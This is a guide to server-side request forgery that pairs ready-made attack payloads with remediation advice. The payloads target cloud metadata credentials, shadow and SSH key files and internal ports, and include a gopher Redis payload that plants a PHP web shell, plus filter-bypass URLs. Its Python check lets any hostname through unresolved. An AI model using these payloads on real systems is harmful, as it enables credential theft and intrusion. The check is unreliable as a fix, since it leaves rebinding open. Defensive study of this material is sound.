# Server-Side Request Forgery (SSRF) — CWE-918 Detection & Remediation Guide

## What Is SSRF?
Server-Side Request Forgery (SSRF) occurs when an attacker makes the server issue HTTP requests to arbitrary destinations. Requests originate from the trusted server, bypassing firewalls and network segmentation.

## OWASP Classification
- **OWASP Top 10**: A10:2021 — Server-Side Request Forgery
- **CWE**: CWE-918 (Server-Side Request Forgery)
- **CVSS typical range**: 5.3–9.8 (Medium to Critical)

## Exploitation Techniques

### Cloud Metadata Extraction
The most critical SSRF attack — steal cloud credentials:
```
# AWS (IMDSv1) — retrieve IAM role credentials
http://169.254.169.254/latest/meta-data/
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.169.254/latest/meta-data/iam/security-credentials/ROLE_NAME

# GCP
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
http://169.254.169.254/metadata/instance?api-version=2021-02-01
```

### Internal Port Scanning
```
# Scan for internal services by varying port
http://127.0.0.1:22/       → SSH banner
http://127.0.0.1:3306/     → MySQL
http://127.0.0.1:6379/     → Redis
http://127.0.0.1:9200/     → Elasticsearch
http://127.0.0.1:27017/    → MongoDB
http://192.168.1.1/admin   → Router admin panel
```

### Reading Local Files
```
file:///etc/passwd
file:///etc/shadow
file:///proc/self/environ    → environment variables (may contain secrets)
file:///home/user/.ssh/id_rsa
file:///c:/windows/win.ini   → Windows
```

### Attacking Internal Services
```
# Redis command execution via SSRF
gopher://127.0.0.1:6379/_SET%20shell%20%22<%3fphp%20system($_GET['cmd'])%3b%20%3f>%22%0D%0ACONFIG%20SET%20dir%20/var/www/html%0D%0ACONFIG%20SET%20dbfilename%20shell.php%0D%0ASAVE

# Memcached injection
gopher://127.0.0.1:11211/_set%20key%200%2060%205%0D%0Avalue%0D%0A
```

### IP Address Bypass Techniques
```
# Decimal IP (127.0.0.1)
http://2130706433/

# Hex IP
http://0x7f000001/

# Octal
http://0177.0.0.1/

# IPv6
http://[::1]/
http://[0:0:0:0:0:ffff:127.0.0.1]/

# DNS rebinding — register a domain that resolves to 127.0.0.1
http://spoofed.burpcollaborator.net/

# URL tricks
http://127.0.0.1@attacker.com/
http://attacker.com#@127.0.0.1/
```

## Remediation

### URL Allowlisting
```python
import ipaddress
from urllib.parse import urlparse

BLOCKED_RANGES = [
    ipaddress.ip_network("127.0.0.0/8"),
    ipaddress.ip_network("10.0.0.0/8"),
    ipaddress.ip_network("172.16.0.0/12"),
    ipaddress.ip_network("192.168.0.0/16"),
    ipaddress.ip_network("169.254.0.0/16"),
]

def is_url_safe(url: str) -> bool:
    parsed = urlparse(url)
    if parsed.scheme not in ("http", "https"):
        return False
    try:
        ip = ipaddress.ip_address(parsed.hostname)
        return not any(ip in net for net in BLOCKED_RANGES)
    except ValueError:
        return True  # hostname, resolve and re-check
```

### Network-Level Controls
- Block outbound requests to internal IPs from the application server
- Use IMDSv2 (AWS) which requires a PUT with TTL header
- Disable unnecessary URL schemes (file://, gopher://, dict://)

## ZAP Detection
- **Scanner Plugin ID 40046**: Server Side Request Forgery
